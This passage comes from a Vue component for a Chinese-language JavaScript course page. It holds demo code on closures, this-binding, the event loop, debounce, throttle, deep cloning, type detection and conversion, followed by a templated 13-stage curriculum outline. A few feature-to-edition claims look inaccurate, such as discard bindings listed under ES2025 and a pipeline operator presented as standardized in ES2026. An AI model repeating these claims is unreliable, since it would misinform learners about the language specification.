  lines.push('  4. call/apply/bind → 手动指定 this')
  function greet(this: { name: string }) { return `你好${this.name}` }
  lines.push(`     eg: greet.call({name:'李四'}) → "${greet.call({ name: '李四' })}"`)
  lines.push('  5. 箭头函数 → 继承外层词法 this（不可修改）')
  lines.push('')

  // 闭包
  lines.push('─ 闭包 Closure ─')
  function createCounter(init = 0) {
    let count = init
    return { inc: () => ++count, get: () => count }
  }
  const c1 = createCounter()
  c1.inc(); c1.inc()
  lines.push(`  createCounter(): inc()×2 → get() = ${c1.get()}`)
  lines.push('  作用：私有变量、防抖节流、柯里化、模块化')
  lines.push('  注意：闭包会持有外部变量引用，不释放可能内存泄漏')
  lines.push('')

  // 原型链
  lines.push('─ 原型链 ─')
  const arr2 = [1, 2, 3]
  lines.push(`  [1,2,3] instanceof Array: ${arr2 instanceof Array}`)
  lines.push(`  Object.getPrototypeOf([]) === Array.prototype: true`)
  lines.push('  查找链: 实例 → 构造函数.prototype → Object.prototype → null')

  // 事件循环
  lines.push('\n─ 事件循环 EventLoop ─')
  lines.push('  宏任务: setTimeout, setInterval, I/O')
  lines.push('  微任务: Promise.then, MutationObserver, queueMicrotask')
  lines.push('  执行顺序: 同步代码 → 清空微任务队列 → 一个宏任务 → 循环')
  lines.push('  ⚠️ 经典面试: await 后面的代码相当于 .then() 里的微任务！')

  demoCore.value = lines.join('\n')
}

// ==================== 阶段 10：手写 API Demo ====================
const demoHandwrite = ref('')
function runHandwrite() {
  const lines: string[] = ['【手写原生 API 核心思路】\n']

  // 简易防抖
  lines.push('─ 防抖（debounce）—— 最后一次才执行 ─')
  lines.push(`  function debounce(fn, delay) {`)
  lines.push(`    let timer`)
  lines.push(`    return (...args) => {`)
  lines.push(`      clearTimeout(timer)`)
  lines.push(`      timer = setTimeout(() => fn(...args), delay)`)
  lines.push(`    }`)
  lines.push(`  }`)
  lines.push('  场景：输入框搜索（等用户停止输入再发请求）')
  lines.push('')

  // 简易节流
  lines.push('─ 节流（throttle）—— 固定频率执行 ─')
  lines.push(`  function throttle(fn, delay) {`)
  lines.push(`    let last = 0`)
  lines.push(`    return (...args) => {`)
  lines.push(`      const now = Date.now()`)
  lines.push(`      if (now - last >= delay) { fn(...args); last = now }`)
  lines.push(`    }`)
  lines.push(`  }`)
  lines.push('  场景：滚动事件、按钮防重复点击')
  lines.push('')

  // 简易深拷贝
  lines.push('─ 深拷贝（deepClone）核心思路 ─')
  lines.push(`  function deepClone(obj, map = new WeakMap()) {`)
  lines.push(`    if (typeof obj !== 'object' || obj === null) return obj`)
  lines.push(`    if (map.has(obj)) return map.get(obj) // 循环引用`)
  lines.push(`    const clone = Array.isArray(obj) ? [] : {}`)
  lines.push(`    map.set(obj, clone)`)
  lines.push(`    for (const key of Object.keys(obj)) {`)
  lines.push(`      clone[key] = deepClone(obj[key], map)`)
  lines.push(`    }`)
  lines.push(`    return clone`)
  lines.push(`  }`)

  // 发布订阅
  lines.push('\n─ 发布订阅模式 ─')
  const events: Record<string, Array<(...args: unknown[]) => void>> = {}
  const bus = {
    on: (e: string, fn: (...args: unknown[]) => void) => { (events[e] ??= []).push(fn) },
    emit: (e: string, ...args: unknown[]) => events[e]?.forEach(fn => fn(...args)),
  }
  const logs: string[] = []
  bus.on('login', (u: unknown) => logs.push(`登录: ${u}`))
  bus.emit('login', 'admin')
  lines.push(`  bus.on('login', fn); bus.emit('login', 'admin') → "${logs[0]}"`)

  demoHandwrite.value = lines.join('\n')
}

// ==================== 阶段 2 新增 Demo：原始类型详解 ====================
const demoS2_1_Types = ref('')
function runS2_1_Types() {
  const lines: string[] = ['【7大原始类型深度演示】\n']

  // Number
  lines.push('─ Number ─')
  lines.push(`  十进制 42 = ${42}, 二进制 0b1010 = ${0b1010}, 八进制 0o52 = ${0o52}, 十六进制 0x2a = ${0x2a}`)
  lines.push(`  NaN: typeof NaN = "${typeof NaN}"（NaN 是 Number 类型！）`)
  lines.push(`  NaN === NaN → false（JS 中唯一不自等的值！）, 正确判断: Number.isNaN(NaN) = ${Number.isNaN(NaN)}`)
  lines.push(`  Infinity: 1/0 = ${1 / 0}, -1/0 = ${-1 / 0}`)
  lines.push(`  ⚠️ 0.1 + 0.2 = ${0.1 + 0.2}（IEEE754 浮点精度丢失！）`)
  lines.push(`  修复: (0.1*10 +0.2*10)/10 = ${(0.1 * 10 + 0.2 * 10) / 10}`)
  lines.push(`  Number.EPSILON: Math.abs(0.1+0.2 - 0.3) < Number.EPSILON = ${Math.abs(0.1 + 0.2 - 0.3) < Number.EPSILON}`)
  lines.push('')

  // Null vs Undefined
  lines.push('─ Null vs Undefined ─')
  lines.push(`  let a; → a = ${typeof (() => { let a: undefined; return a })()}（声明未赋值 = undefined）`)
  lines.push(`  null 是人为赋值的"空"：typeof null = "${typeof null}"（历史bug）`)
  lines.push(`  null == undefined → ${null == undefined}（宽松相等）`)
  lines.push(`  null === undefined → ${null === undefined}（严格不等，不同类型）`)
  lines.push('')

  // Symbol
  lines.push('─ Symbol（唯一值）─')
  const s1 = Symbol('id')
  const s2 = Symbol('id')
  lines.push(`  Symbol('id') === Symbol('id') → ${s1 as any === s2}（描述相同但值不同！）`)
  lines.push(`  Symbol.for('key') === Symbol.for('key') → ${Symbol.for('key') === Symbol.for('key')}（全局注册表）`)
  const obj = { [s1]: '私有属性', name: '公开属性' }
  lines.push(`  用作对象键：{[Symbol('id')]: 'value'} 不可被 for...in 或 Object.keys 枚举`)
  lines.push(`  Object.keys: [${Object.keys(obj)}], Symbol属性: [${Object.getOwnPropertySymbols(obj).length}个]`)
  lines.push(`  内置 Symbol：Symbol.iterator / Symbol.toStringTag / Symbol.toPrimitive`)
  lines.push('')

  // BigInt
  lines.push('─ BigInt（大整数）─')
  const big = 9007199254740993n
  lines.push(`  Number 最大安全整数: ${Number.MAX_SAFE_INTEGER}`)
  lines.push(`  BigInt: 9007199254740993n = ${big}`)
  lines.push(`  BigInt 运算: ${big} + 1n = ${big + 1n}`)
  lines.push(`  注意：BigInt 不能与 Number 混运算 → 需要显式转换`)
  lines.push('')

  // String & 模板字符串
  lines.push('─ 字符串 & 模板字符串 ─')
  const name = '张三', age = 28
  lines.push(`  单引号: 'hello'、双引号: "hello"、反引号: \`hello\``)
  lines.push(`  模板字符串: \`\${name}今年\${age}岁\` → "${name}今年${age}岁"`)
  lines.push(`  多行文本:\n` + `    第一行\n    第二行\n    第三行（无需 \\n）`)
  lines.push(`  嵌入表达式: 1+2=\${1 + 2} → "1+2=${1 + 2}"`)

  demoS2_1_Types.value = lines.join('\n')
}

// ==================== 阶段 2 新增 Demo：类型检测方法 ====================
const demoS2_1_Detect = ref('')
function runS2_1_Detect() {
  const lines: string[] = ['【typeof / toString.call / instanceof 对比】\n']

  lines.push('─ typeof 缺陷 ─')
  lines.push(`  typeof 42        → "${typeof 42}"`)
  lines.push(`  typeof 'hello'   → "${typeof 'hello'}"`)
  lines.push(`  typeof true      → "${typeof true}"`)
  lines.push(`  typeof undefined → "${typeof undefined}"`)
  lines.push(`  typeof null      → "${typeof null}"（⚠️ 返回 "object" — 历史bug）`)
  lines.push(`  typeof []        → "${typeof []}"（⚠️ 无法区分数组）`)
  lines.push(`  typeof {}        → "${typeof {}}"（⚠️ 无法细分对象类型）`)
  lines.push(`  typeof (()=>{})  → "${typeof (() => {})}"（函数能识别）`)
  lines.push(`  typeof Symbol()  → "${typeof Symbol()}"`)
  lines.push(`  typeof 123n      → "${typeof 123n}"`)
  lines.push('')

  lines.push('─ Object.prototype.toString.call — 精准判断 ─')
  const tag = (v: unknown) => Object.prototype.toString.call(v).slice(8, -1)
  lines.push(`  toString.call(42)        → "${tag(42)}"`)
  lines.push(`  toString.call(null)      → "${tag(null)}"`)
  lines.push(`  toString.call([])        → "${tag([])}"`)
  lines.push(`  toString.call({})        → "${tag({})}"`)
  lines.push(`  toString.call(new Date())→ "${tag(new Date())}"`)
  lines.push(`  toString.call(/regex/)   → "${tag(/regex/)}"`)
  lines.push(`  toString.call(new Map()) → "${tag(new Map())}"`)
  lines.push('')

  lines.push('─ instanceof — 检测原型链 ─')
  lines.push(`  [] instanceof Array  → ${[] instanceof Array}`)
  lines.push(`  [] instanceof Object → ${[] instanceof Object}（数组也是对象！）`)
  lines.push(`  {} instanceof Object → ${{} instanceof Object}`)
  lines.push(`  new Date() instanceof Date → ${new Date() instanceof Date}`)
  lines.push('  原理：检查构造函数的 prototype 是否在对象的原型链上')

  demoS2_1_Detect.value = lines.join('\n')
}

// ==================== 阶段 2 新增 Demo：数据转换 ====================
const demoS2_1_Convert = ref('')
function runS2_1_Convert() {
  const lines: string[] = ['【隐式 & 显式数据转换】\n']

  lines.push('─ 隐式转换（== / 算数运算）─')
  lines.push(`  1 + '2'        → "${1 + '2'}"（数字+字符串→字符串拼接）`)
  lines.push(`  '5' - 2        → ${'5' as any - 2}（字符串→数字）`)
  lines.push(`  '6' * '3'      → ${('6' as any) * ('3' as any)}（都用 Number() 转）`)
  lines.push(`  true + 1       → ${true as any + 1}（true→1）`)
  lines.push(`  false + 1      → ${false as any + 1}（false→0）`)
  lines.push(`  [1,2] + [3,4]  → "${[1, 2] as any + [3, 4]}"（数组→字符串再拼接）`)
  lines.push(`  [] + []        → "${[] as any + []}"（空数组→空字符串）`)
  lines.push(`  0 == '0'       → ${0 as any == '0'}（⚠️ 字符串转数字）`)
  lines.push(`  0 == []        → true（⚠️ []→\"\"→0, 0==0 为 true）`)
  lines.push('')

  lines.push('─ 显式转换 ─')
  lines.push(`  Number('42')     → ${Number('42')}`)
  lines.push(`  Number('42abc')  → ${Number('42abc')}（NaN）`)
  lines.push(`  parseInt('42px') → ${parseInt('42px')}（遇到非数字停止）`)
  lines.push(`  parseFloat('3.14m') → ${parseFloat('3.14m')}`)
  lines.push(`  String(123)      → "${String(123)}"`)
  lines.push(`  Boolean(0)       → ${Boolean(0)}`)
  lines.push(`  Boolean('')      → ${Boolean('')}`)
  lines.push(`  Boolean('hello') → ${Boolean('hello')}`)
  lines.push('')

  lines.push('─ 6大假值（Falsy）真值表 ─')
  const falsy: unknown[] = [false, 0, '', null, undefined, NaN]
  falsy.forEach(v => lines.push(`  Boolean(${JSON.stringify(v)}) = ${Boolean(v)}`))
  lines.push(`  其余所有值都是 Truthy（包括 \"0\", \"false\", [], {}）`)

  demoS2_1_Convert.value = lines.join('\n')
}

// ==================== 阶段 2 新增 Demo：对象基础 ====================
const demoObjects = ref('')
function runObjects() {
  const lines: string[] = ['【对象基础操作】\n']

  // 创建 & 属性操作
  lines.push('─ 创建 & 属性增删改查 ─')
  const user = { name: '张三', age: 28 }
  lines.push(`  创建: { name: '张三', age: 28 }`)
  lines.push(`  点号访问: user.name = "${user.name}"`)
  lines.push(`  方括号访问: user['age'] = ${(user as Record<string, unknown>)['age']}（支持动态属性名）`)
  const key = 'name'
  lines.push(`  const key='name'; user[key] = "${(user as Record<string, unknown>)[key]}"`)
  ;(user as Record<string, unknown>).hobby = '编程'
  lines.push(`  新增属性: user.hobby = '编程' → ${JSON.stringify(user)}`)
  ;(user as { age?: number }).age = undefined as any
  delete (user as { age?: number }).age
  lines.push(`  删除属性: delete user.age → ${JSON.stringify(user)}`)
  lines.push(`  in 操作符: 'name' in user = ${'name' in user}`)
  lines.push('')

  // 点语法 vs 方括号
  lines.push('─ . 语法 vs [] 语法 ─')
  lines.push(`  点语法：简单直接，键名必须是合法标识符`)
  lines.push(`  方括号：可用变量、表达式、含特殊字符的键`)
  const obj2 = { 'my-key': 'value', '123': 'number-key' }
  lines.push(`  例: {'my-key': 'value'} → obj2['my-key'] = "${obj2['my-key']}"`)
  lines.push(`  但 obj2.my-key 会报错（解释为减法运算）`)
  lines.push('')

  // 属性描述
  lines.push('─ 对象属性特征 ─')
  lines.push(`  每个属性都有 3 个特征（用 Object.getOwnPropertyDescriptor 查看）：`)
  const desc = Object.getOwnPropertyDescriptor(user, 'name')
  lines.push(`  user.name:`)
  lines.push(`    writable:     ${desc?.writable}（可修改值）`)
  lines.push(`    enumerable:   ${desc?.enumerable}（可被 for...in 枚举）`)
  lines.push(`    configurable: ${desc?.configurable}（可被 delete / 修改特征）`)

  demoObjects.value = lines.join('\n')
}
</script>

<template>
  <div class="js-demos-layout" :class="{ 'toc-hidden': !tocSidebarVisible }">
    <!-- ==================== 左侧目录 ==================== -->
    <aside class="toc-sidebar" v-show="tocSidebarVisible">
      <div class="toc-title">📑 目录</div>
      <nav class="toc-nav">
        <template v-for="item in tocData" :key="item.id">
          <!-- Level 1 -->
          <div
            :class="['toc-item', 'toc-l1', { active: activeId === item.id }]"
            @click="scrollToSection(item.id)"
          >
            <span
              v-if="item.children?.length"
              class="toc-toggle"
              @click.stop="toggleToc(item.id)"
            >{{ expandedIds.has(item.id) ? '▾' : '▸' }}</span>
            <span v-else class="toc-toggle toc-dot">•</span>
            <span class="toc-label">{{ item.label }}</span>
          </div>
          <!-- Level 2 & 3 (展开时显示) -->
          <template v-if="item.children && expandedIds.has(item.id)">
            <template v-for="sub in item.children" :key="sub.id">
              <div
                :class="['toc-item', 'toc-l2', { active: activeId === sub.id }]"
                @click="scrollToSection(sub.id)"
              >
                <span
                  v-if="sub.children?.length"
                  class="toc-toggle"
                  @click.stop="toggleToc(sub.id)"
                >{{ expandedIds.has(sub.id) ? '▾' : '▸' }}</span>
                <span v-else class="toc-toggle toc-dot">•</span>
                <span class="toc-label">{{ sub.label }}</span>
              </div>
              <template v-if="sub.children && expandedIds.has(sub.id)">
                <div
                  v-for="leaf in sub.children" :key="leaf.id"
                  :class="['toc-item', 'toc-l3', { active: activeId === leaf.id }]"
                  @click="scrollToSection(leaf.id)"
                >
                  <span class="toc-label">{{ leaf.label }}</span>
                </div>
              </template>
            </template>
          </template>
        </template>
      </nav>
    </aside>

    <!-- 目录切换按钮 -->
    <button class="toc-toggle-btn" @click="toggleTocSidebar" :title="tocSidebarVisible ? '隐藏目录' : '显示目录'">
      {{ tocSidebarVisible ? '◀' : '▶' }}
    </button>

    <!-- ==================== 主内容区 ==================== -->
    <main class="js-demos-content">
  <div class="card" id="overview">
    <h3>💻 ES2026+ JavaScript 从零基础 → 源码级精通</h3>
    <p style="color: var(--color-text-dim); font-size: 14px; margin-bottom: 16px;">
      完整 <strong>13 阶段</strong>学习路线。每个阶段点击下方按钮查看详细知识点和交互演示。
    </p>

    <!-- ==================== 阶段概览 ==================== -->
    <div class="stage-overview">
      <div class="stage-card s-warm">
        <div class="sc-head"><span class="sc-num">1</span><span class="sc-title">通用计算机知识</span><span class="sc-days">1天</span></div>
        <div class="sc-tags">
          <code>JS起源&Brendan Eich</code>
          <code>HTML/CSS/JS三剑客</code>
          <code>3种书写位置</code>
          <code>defer/async/module</code>
          <code>Chrome DevTools</code>
          <code>VSCode+ESLint</code>
        </div>
      </div>
      <div class="stage-card s-core">
        <div class="sc-head"><span class="sc-num">2 ★</span><span class="sc-title">JS 基础语法</span><span class="sc-days">5~7天</span></div>
        <div class="sc-tags">
          <code>var/let/const+TDZ</code>
          <code>typeof&7大类型</code>
          <code>运算符&===vs==</code>
          <code>if/switch/for/while</code>
          <code>数组/对象基础操作</code>
          <code>函数(3种)/箭头/IIFE</code>
        </div>
      </div>
      <div class="stage-card s-warm">
        <div class="sc-head"><span class="sc-num">3</span><span class="sc-title">ES5 语法体系</span><span class="sc-days">3天</span></div>
        <div class="sc-tags">
          <code>'use strict'限制</code>
          <code>map/filter/reduce</code>
          <code>forEach/some/every</code>
          <code>JSON.stringify/parse</code>
          <code>Object.defineProperty</code>
        </div>
      </div>
      <div class="stage-card s-core">
        <div class="sc-head"><span class="sc-num">4 ★</span><span class="sc-title">ES2015~ES2026 特性</span><span class="sc-days">全覆盖</span></div>
        <div class="sc-tags">
          <code>ES6:class/Promise/Set/Map</code>
          <code>ES2020:?. / ?? / BigInt</code>
          <code>ES2023:toSorted/with</code>
          <code>ES2024:Object.groupBy</code>
          <code>ES2025:迭代器工具</code>
          <code>ES2026:|>/Temporal</code>
        </div>
      </div>
      <div class="stage-card s-warm">
        <div class="sc-head"><span class="sc-num">5</span><span class="sc-title">内置对象深度</span><span class="sc-days">4天</span></div>
        <div class="sc-tags">
          <code>String不可变/API</code>
          <code>Number浮点精度IEEE</code>
          <code>RegExp元字符/断言</code>
          <code>Date→Temporal API</code>
          <code>深浅拷贝原理</code>
          <code>Array/Object全原型</code>
        </div>
      </div>
      <div class="stage-card s-core">
        <div class="sc-head"><span class="sc-num">6 ★</span><span class="sc-title">JS 异步体系</span><span class="sc-days">5天</span></div>
        <div class="sc-tags">
          <code>单线程&事件循环</code>
          <code>回调→Promise→async</code>
          <code>then/catch/finally</code>
          <code>Promise.all/race</code>
          <code>try/catch错误捕获</code>
          <code>并发控制&限流</code>
        </div>
      </div>
      <div class="stage-card s-warm">
        <div class="sc-head"><span class="sc-num">7</span><span class="sc-title">BOM/DOM + Node.js</span><span class="sc-days">7天</span></div>
        <div class="sc-tags">
          <code>DOM选择器&增删改</code>
          <code>事件冒泡/捕获/委托</code>
          <code>BOM:location/storage</code>
          <code>Node:fs/path/http</code>
          <code>手写静态服务器</code>
        </div>
      </div>
      <div class="stage-card s-core">
        <div class="sc-head"><span class="sc-num">8 ★</span><span class="sc-title">JS 底层核心原理</span><span class="sc-days">8~10天</span></div>
        <div class="sc-tags">
          <code>执行上下文EC</code>
          <code>作用域链(词法)</code>
          <code>闭包Closure实战</code>
          <code>this五大绑定规则</code>
          <code>原型链→class本质</code>
          <code>EventLoop宏/微任务</code>
          <code>内存&GC机制</code>
        </div>
      </div>
      <div class="stage-card s-warm">
        <div class="sc-head"><span class="sc-num">9</span><span class="sc-title">TS 7.0 无缝衔接</span><span class="sc-days">5天</span></div>
        <div class="sc-tags">
          <code>类型标注基础</code>
          <code>Interface/Type/泛型</code>
          <code>工具类型Partial等</code>
          <code>🆕 Go编译器10倍速</code>
          <code>👉 见下方TS区</code>
        </div>
      </div>
      <div class="stage-card s-proj">
        <div class="sc-head"><span class="sc-num">10</span><span class="sc-title">手写API & 设计模式</span><span class="sc-days">5天</span></div>
        <div class="sc-tags">
          <code>防抖(debounce)</code>
          <code>节流(throttle)</code>
          <code>深拷贝(deepClone)</code>
          <code>手写Promise/new</code>
          <code>发布订阅/观察者</code>
          <code>单例/工厂/代理</code>
        </div>
      </div>
      <div class="stage-card s-warm">
        <div class="sc-head"><span class="sc-num">11</span><span class="sc-title">JS 工程化体系</span><span class="sc-days">4天</span></div>
        <div class="sc-tags">
          <code>模块化CommonJS→ESM</code>
          <code>Git规范提交</code>
          <code>Vite打包&HMR</code>
          <code>ESLint+Prettier</code>
          <code>Vitest单元测试</code>
          <code>polyfill兼容处理</code>
        </div>
      </div>
      <div class="stage-card s-warm">
        <div class="sc-head"><span class="sc-num">12</span><span class="sc-title">性能优化 & 安全</span><span class="sc-days">4天</span></div>
        <div class="sc-tags">
          <code>DOM缓存&虚拟列表</code>
          <code>DevTools内存排查</code>
          <code>HTTP强/协商缓存</code>
          <code>XSS跨站脚本防护</code>
          <code>CSRF Token校验</code>
          <code>禁止eval()注入</code>
        </div>
      </div>
      <div class="stage-card s-proj stage-card-last">
        <div class="sc-head"><span class="sc-num">13 ★</span><span class="sc-title">全栈综合实战项目</span><span class="sc-days">7~10天</span></div>
        <div class="sc-tags">
          <code>TS7+Vite企业后台</code>
          <code>路由/权限/表格/弹窗</code>
          <code>请求封装&拦截器</code>
          <code>Node http静态+API</code>
          <code>JSON文件CRUD</code>
          <code>跨域&登录中间件</code>
        </div>
      </div>
    </div>
  </div>

  <!-- ==================== 1.1：通用计算机知识 ==================== -->
  <div class="card stage-section" id="s1-1">
    <div class="stage-header" id="stage-1"><span class="stage-badge s-warm">阶段1</span><h3>1.1 通用计算机知识（1天）</h3></div>
    <p class="demo-explain">正式开始写代码前，先建立对 <strong>「程序是什么、JS 是什么、在哪跑、用什么写」</strong> 的整体认知。</p>

    <!-- 1. 程序 & 语言分类 -->
    <div class="stage1-item" id="s1-1-1">
      <h4>① 程序、编程语言、编译型 vs 解释型</h4>
      <CodeBlock :code="codeS1_1_1" />
    </div>

    <!-- 2. JS 起源 & 运行载体 -->
    <div class="stage1-item" id="s1-1-2">
      <h4>② JS 是什么、谁创造、在哪运行</h4>
      <CodeBlock :code="codeS1_1_2" />
    </div>

    <!-- 3. 前端三剑客 -->
    <div class="stage1-item" id="s1-1-3">
      <h4>③ 前端三剑客：HTML + CSS + JS 分工</h4>
      <CodeBlock :code="codeS1_1_3" />
    </div>

    <!-- 4. 三种书写位置 -->
    <div class="stage1-item" id="s1-1-4">
      <h4>④ JS 三种书写位置（优先级：外部文件 &gt; 内嵌 &gt; 行内）</h4>
      <CodeBlock :code="codeS1_1_4" />
    </div>

    <!-- 5. script 标签属性 -->
    <div class="stage1-item" id="s1-1-5">
      <h4>⑤ script 加载属性：defer / async / type="module"</h4>
      <CodeBlock :code="codeS1_1_5" />
    </div>

    <!-- 6. 开发工具 -->
    <div class="stage1-item" id="s1-1-6">
      <h4>⑥ 开发工具：Chrome DevTools + VSCode</h4>
      <CodeBlock :code="codeS1_1_6" />
    </div>
  </div>

  <!-- ==================== 1.2：JS 运行基础概念 ==================== -->
  <div class="card stage-section" id="s1-2">
    <div class="stage-header"><h3>📝 1.2 JS 运行基础概念</h3></div>
    <p class="demo-explain">写代码前必须了解的 <strong>输出/注释/分号/命名/关键字</strong> 五大基础规范。</p>

    <!-- 1. 输出方式 -->
    <div class="stage1-item" id="s1-2-1">
      <h4>① 输出方式：console 家族 / alert / document.write</h4>
      <CodeBlock :code="codeS1_2_1" />
    </div>

    <!-- 2. 注释规范 -->
    <div class="stage1-item" id="s1-2-2">
      <h4>② 注释规范：单行 / 多行 / 文档注释</h4>
      <CodeBlock :code="codeS1_2_2" />
    </div>

    <!-- 3. 分号规则 -->
    <div class="stage1-item" id="s1-2-3">
      <h4>③ 语句分号规则：ASI 自动分号插入机制</h4>
      <CodeBlock :code="codeS1_2_3" />
    </div>

    <!-- 4. 命名规则 -->
    <div class="stage1-item" id="s1-2-4">
      <h4>④ 标识符命名规则 & 变量命名规范</h4>
      <CodeBlock :code="codeS1_2_4" />
    </div>

    <!-- 5. 保留关键字 -->
    <div class="stage1-item" id="s1-2-5">
      <h4>⑤ JS 保留关键字 & 严格区分大小写</h4>
      <CodeBlock :code="codeS1_2_5" />
    </div>

    <!-- 配套练习 -->
    <div class="stage1-item" id="s1-2-p">
      <h4>🛠 配套练习</h4>
      <CodeBlock :code="codeS1_2_practice" />
    </div>
  </div>

  <!-- ==================== 阶段 2：JS 基础语法 ==================== -->
  <div class="card stage-section" id="stage-2">
    <div class="stage-header"><span class="stage-badge s-core">阶段2</span><h3>2.0 JS 基础语法（5~7天）★ 核心</h3></div>
    <p class="demo-explain">精细化拆解每一个语法细节。2.1～2.6 涵盖 <strong>变量/类型/运算符/流程/数组/对象/函数</strong> 七大基础。</p>

    <!-- ========== 2.1 变量声明与数据类型 ========== -->
    <div class="stage1-item" id="s2-1">
      <h4>2.1 变量声明与数据类型</h4>

      <!-- 2.1.1 变量声明 -->
      <CodeBlock :code="codeS2_1_1" />

      <!-- 2.1.2 7大原始类型 -->
      <CodeBlock :code="codeS2_1_2" />

      <!-- 2.1.3 引用类型 -->
      <CodeBlock :code="codeS2_1_3" />

      <!-- 2.1.4 类型检测 -->
      <CodeBlock :code="codeS2_1_4" />

      <!-- 2.1.5 数据转换 -->
      <CodeBlock :code="codeS2_1_5" />
    </div>

    <!-- ========== 2.2 运算符全集 ========== -->
    <div class="stage1-item" id="s2-2">
      <h4>2.2 运算符全集</h4>
      <CodeBlock :code="codeS2_2" />
    </div>

    <!-- ========== 2.3 流程控制 ========== -->
    <div class="stage1-item" id="s2-3">
      <h4>2.3 流程控制语句</h4>
      <CodeBlock :code="codeS2_3" />
    </div>

    <!-- ========== 2.4 数组基础 ========== -->
    <div class="stage1-item" id="s2-4">
      <h4>2.4 数组基础语法</h4>
      <CodeBlock :code="codeS2_4" />
    </div>

    <!-- ========== 2.5 对象基础 ========== -->
    <div class="stage1-item" id="s2-5">
      <h4>2.5 对象基础语法</h4>
      <CodeBlock :code="codeS2_5" />
    </div>

    <!-- ========== 2.6 函数基础 ========== -->
    <div class="stage1-item" id="s2-6">
      <h4>2.6 函数基础 — JS 一等公民起点</h4>
      <CodeBlock :code="codeS2_6" />
    </div>

    <!-- ========== 配套实操 ========== -->
    <div class="stage1-item" id="s2-practice">
      <h4>🛠 本阶段配套实操</h4>
      <CodeBlock :code="codeS2_practice" />
    </div>
  </div>

  <!-- ==================== 阶段 3：ES5 语法体系 ==================== -->
  <div class="card stage-section" id="stage-3">
    <div class="stage-header"><span class="stage-badge s-warm">阶段3</span><h3>ES5 完整语法体系（3天）</h3></div>
    <div class="stage1-item" id="s3-1">
      <h4>3.1 use strict — 严格模式（ES5 引入，代码质量的主动选择）</h4>
      <CodeBlock :code="codeS3_1" />
    </div>
    <div class="stage1-item" id="s3-2">
      <h4>3.2 ES5 数组高阶方法 — forEach / map / filter / some / every / reduce</h4>
      <CodeBlock :code="codeS3_2" />
    </div>
    <div class="stage1-item" id="s3-3">
      <h4>3.3 JSON — 轻量级数据交换格式，JSON.stringify / JSON.parse</h4>
      <CodeBlock :code="codeS3_3" />
    </div>
    <div class="stage1-item" id="s3-4">
      <h4>3.4 Object.defineProperty — 属性描述符（Vue 2 响应式底层）</h4>
      <CodeBlock :code="codeS3_4" />
    </div>
    <div class="stage1-item" id="s3-5">
      <h4>3.5 对象工具方法 — keys / create / assign / 对象保护层级</h4>
      <CodeBlock :code="codeS3_5" />
    </div>
    <div class="stage1-item" id="s3-6">
      <h4>3.6 数组其他方法 — 查找/排序/截取/拼接/判断</h4>
      <CodeBlock :code="codeS3_6" />
    </div>
    <div class="stage1-item" id="s3-practice">
      <h4>🛠 配套实操 — reduce 三连击（数组去重 / 求和 / 扁平化）</h4>
      <CodeBlock :code="codeS3_practice" />
    </div>
  </div>

  <!-- ==================== 阶段 4：ES2015~2026 特性 ==================== -->
  <div class="card stage-section" id="stage-4">
    <div class="stage-header"><span class="stage-badge s-core">阶段4</span><h3>ES2015~ES2026 逐年特性（全覆盖最新规范）</h3></div>
    <div class="stage1-item" id="s4-1">
      <h4>4.1 ES2015（ES6）里程碑 — let/const 箭头函数 模板字符串 解构 展开 class Promise Set/Map for...of 模块化</h4>
      <CodeBlock :code="codeS4_1" />
    </div>
    <div class="stage1-item" id="s4-2">
      <h4>4.2 ES2016~2017 — async/await + includes + 指数运算符 + Object.values/entries/padStart/padEnd</h4>
      <CodeBlock :code="codeS4_2" />
    </div>
    <div class="stage1-item" id="s4-3">
      <h4>4.3 ES2018~2020 — 可选链 ?. + 空值合并 ?? + BigInt + 动态 import + globalThis</h4>
      <CodeBlock :code="codeS4_3" />
    </div>
    <div class="stage1-item" id="s4-4">
      <h4>4.4 ES2021~2023 — 逻辑赋值 ||= &&= ??= + #私有字段 + toSorted/toReversed/with/toSpliced</h4>
      <CodeBlock :code="codeS4_4" />
    </div>
    <div class="stage1-item" id="s4-5">
      <h4>4.5 ES2024~2026 — Promise.withResolvers + Object.groupBy + Iterator Helpers + 管道操作符 |> + Temporal API</h4>
      <CodeBlock :code="codeS4_5" />
    </div>
    <div class="stage1-item" id="s4-6">
      <h4>4.6 ⭐ ES2020 — 可选链 ?. / 空值合并 ?? / BigInt / dynamic import / globalThis / Promise.allSettled</h4>
      <CodeBlock :code="codeS4_6" />
    </div>
    <div class="stage1-item" id="s4-7">
      <h4>4.7 ES2021 — 逻辑赋值 ||= &&= ??= / String.replaceAll / 数字分隔符 / Promise.any / WeakRef</h4>
      <CodeBlock :code="codeS4_7" />
    </div>
    <div class="stage1-item" id="s4-8">
      <h4>4.8 ES2022 — class #私有字段 / top-level await / Array.at() / Error.cause / Object.hasOwn</h4>
      <CodeBlock :code="codeS4_8" />
    </div>
    <div class="stage1-item" id="s4-9">
      <h4>4.9 ES2023 — toSorted/toReversed/toSpliced/with/Array.findLast/findLastIndex</h4>
      <CodeBlock :code="codeS4_9" />
    </div>
    <div class="stage1-item" id="s4-10">
      <h4>4.10 ES2024 — Object.groupBy/Map.groupBy / Promise.withResolvers / 正则 v-flag / ArrayBuffer传输</h4>
      <CodeBlock :code="codeS4_10" />
    </div>
    <div class="stage1-item" id="s4-11">
      <h4>4.11 ES2025 — Iterator Helpers(map/filter/take/drop) / Set运算方法 / 可弃参数 _ / regex修饰符</h4>
      <CodeBlock :code="codeS4_11" />
    </div>
    <div class="stage1-item" id="s4-12">
      <h4>4.12 ES2026 — 管道操作符 |> / Temporal API / 可弃参数 _ 规范落地</h4>
      <CodeBlock :code="codeS4_12" />
    </div>
    <div class="stage1-item" id="s4-practice">
      <h4>🛠 配套实操 — ES2023 不可变重构 + 可选链 + Object.groupBy + BigInt 计算</h4>
      <CodeBlock :code="codeS4_practice" />
    </div>
    <div class="stage1-item" id="s4-meta">
      <h4>🏁 ES 全阶段配套任务 — 每个新特性3+实操 / 语法糖溯源 / 最新语法重构</h4>
      <CodeBlock :code="codeS4_meta" />
    </div>
  </div>

  <!-- ==================== 阶段 5：内置对象 ==================== -->
  <div class="card stage-section" id="stage-5">
    <div class="stage-header"><span class="stage-badge s-warm">阶段5</span><h3>JS 内置对象深度拆解（4天）</h3></div>
    <div class="stage1-item" id="s5-1">
      <h4>5.1 String — 不可变的字符序列，所有方法返回新字符串</h4>
      <CodeBlock :code="codeS5_1" />
    </div>
    <div class="stage1-item" id="s5-2">
      <h4>5.2 Number & Math — IEEE754 浮点数精度问题 + 常用数学方法</h4>
      <CodeBlock :code="codeS5_2" />
    </div>
    <div class="stage1-item" id="s5-3">
